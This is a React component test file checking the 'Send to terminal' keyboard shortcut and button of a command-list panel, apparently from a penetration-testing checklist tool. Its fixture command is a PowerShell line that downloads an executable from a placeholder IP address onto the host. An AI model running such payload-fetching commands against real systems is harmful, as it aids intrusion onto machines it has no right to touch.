import { act, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { CommandList } from "../../../features/checklist/CommandList/CommandList";
import { commandText } from "../../../features/commands/filledCommand";
import { TerminalEngagementContext } from "../../../features/terminal/sendToTerminal";
import { useTerminalPanelStore } from "../../../features/terminal/useTerminalPanelStore";
import { setOs, SHORTCUTS } from "../../../lib/shortcuts";
import { TooltipProvider } from "../../../ui";
import { usePageShortcutsStore } from "../../../ui/pageShortcuts";

const CMD = commandText({ id: "c1", title: "Fetch it", text: "iwr -Uri http://192.0.2.9/zz.exe -OutFile zz.exe" });

function list(props: { sendKey?: boolean; terminal?: boolean } = {}) {
  const { terminal = true, sendKey } = props;
  const inner = <CommandList commands={[CMD]} {...(sendKey === undefined ? {} : { sendKey })} />;
  return render(
    <TooltipProvider>
      <MemoryRouter>
        {terminal ? <TerminalEngagementContext value="e1">{inner}</TerminalEngagementContext> : inner}
      </MemoryRouter>
    </TooltipProvider>,
  );
}

const groups = () => usePageShortcutsStore.getState().surfaces.map((g) => g.title);

beforeEach(() => {
  setOs("mac");
  usePageShortcutsStore.setState({ surfaces: [] });
});
afterEach(() => vi.restoreAllMocks());

describe("CommandList Send to terminal (RAV-89)", () => {
  it("⌘↵ in a block sends its command, and the page lists the key under Command blocks while the list is shown", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const view = list();
    expect(usePageShortcutsStore.getState().surfaces).toEqual([
      expect.objectContaining({ title: "Command blocks", hints: [expect.objectContaining({ keys: SHORTCUTS.sendToTerminal })] }),
    ]);
    act(() => screen.getByRole("button", { name: "Copy command: Fetch it" }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledWith("e1", null, CMD.copied);
    view.unmount();
    expect(groups()).toEqual([]);
  });

  it("with sendKey false (Transfer), ⌘↵ is left to the page and the button alone sends; no key is listed", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const page = vi.fn((e: KeyboardEvent) => e.defaultPrevented);
    window.addEventListener("keydown", page);
    const user = userEvent.setup();
    try {
      list({ sendKey: false });
      expect(groups()).toEqual([]);
      act(() => screen.getByRole("button", { name: "Copy command: Fetch it" }).focus());
      await user.keyboard("{Meta>}{Enter}{/Meta}");
      expect(send).not.toHaveBeenCalled();
      // The page's own ⌘↵ (Transfer's copy and log) still hears it, not handled.
      expect(page.mock.results.some((r) => r.value === false)).toBe(true);
      await user.click(screen.getByRole("button", { name: "Send to terminal: Fetch it" }));
      expect(send).toHaveBeenCalledWith("e1", null, CMD.copied);
    } finally {
      window.removeEventListener("keydown", page);
    }
  });

  it("without a terminal panel there is no Send and no key listed", () => {
    list({ terminal: false });
    expect(screen.queryByRole("button", { name: /^Send to terminal/ })).toBeNull();
    expect(groups()).toEqual([]);
  });

  it("several lists on a page list the key once", () => {
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    list();
    list();
    expect(groups()).toEqual(["Command blocks"]);
  });
});
